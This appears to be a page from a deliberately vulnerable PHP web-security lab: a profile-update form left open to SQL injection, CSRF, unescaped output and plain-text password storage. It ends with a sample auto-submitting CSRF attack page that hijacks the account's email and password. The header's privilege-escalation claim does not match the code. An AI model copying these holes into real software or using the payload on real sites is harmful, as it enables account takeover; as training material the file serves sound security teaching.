<?php
// ============================================================
// Profile Update
// VULNERABILITY: CSRF - no token validation
// VULNERABILITY: SQL Injection in UPDATE
// VULNERABILITY: Privilege escalation - role field changeable
// ============================================================
require_once 'config.php';
$user = getCurrentUser($conn);

if (!$user) {
    header('Location: login.php');
    exit();
}

$success = '';
$error   = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $full_name = $_POST['full_name'];
    $email     = $_POST['email'];
    $password  = $_POST['password'];
    $uid       = $user['id'];

    // CSRF: No token checked - any site can POST to this endpoint

    if (!empty($password)) {
        // SQLI VULNERABLE UPDATE + plain text password
        $query = "UPDATE users SET full_name='$full_name', email='$email', password='$password' WHERE id=$uid";
    } else {
        $query = "UPDATE users SET full_name='$full_name', email='$email' WHERE id=$uid";
    }

    if (mysqli_query($conn, $query)) {
        $success = "Profile updated successfully!";
        $user = getCurrentUser($conn); // Refresh
    } else {
        $error = "Update failed: " . mysqli_error($conn);
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>My Profile — UniAdmit</title>
    <link rel="stylesheet" href="../css/style.css">
</head>
<body>
<?php include '../includes/nav.php'; ?>
<main class="main-content">
    <div class="container container-narrow">
        <div class="page-header">
            <h1>My Profile</h1>
            <p>Update your account information</p>
        </div>

        <?php if ($success): ?>
            <div class="alert alert-success"><?= $success ?></div>
        <?php endif; ?>
        <?php if ($error): ?>
            <div class="alert alert-error"><?= $error ?></div>
        <?php endif; ?>

        <div class="card">
            <!-- No CSRF token in form - CSRF vulnerability -->
            <form method="POST" action="profile.php" id="profileForm">
                <div class="form-group">
                    <label>Full Name</label>
                    <input type="text" name="full_name" value="<?= $user['full_name'] ?>">
                </div>
                <div class="form-group">
                    <label>Email</label>
                    <input type="text" name="email" value="<?= $user['email'] ?>">
                </div>
                <div class="form-group">
                    <label>New Password <small>(leave blank to keep current)</small></label>
                    <input type="password" name="password" placeholder="New password">
                </div>
                <div class="form-group">
                    <label>Username</label>
                    <input type="text" value="<?= $user['username'] ?>" disabled>
                    <small>Username cannot be changed</small>
                </div>
                <div class="form-group">
                    <label>Account Role</label>
                    <input type="text" value="<?= $user['role'] ?>" disabled>
                </div>
                <button type="submit" class="btn btn-primary">Update Profile</button>
            </form>
        </div>

        <div class="lab-hint mt-20">
            <strong>🔬 CSRF Lab:</strong> This form has no CSRF token. Create an external HTML page that auto-submits to this endpoint.
            <br><br>
            <strong>Example attack page:</strong>
            <pre><code>&lt;form action="http://localhost/admission_portal/php/profile.php"
      method="POST" id="csrf"&gt;
  &lt;input name="full_name" value="Hacked"&gt;
  &lt;input name="email" value="hacker@evil.com"&gt;
  &lt;input name="password" value="hacked123"&gt;
&lt;/form&gt;
&lt;script&gt;document.getElementById('csrf').submit();&lt;/script&gt;</code></pre>
        </div>
    </div>
</main>
<?php include '../includes/footer.php'; ?>
</body>
</html>
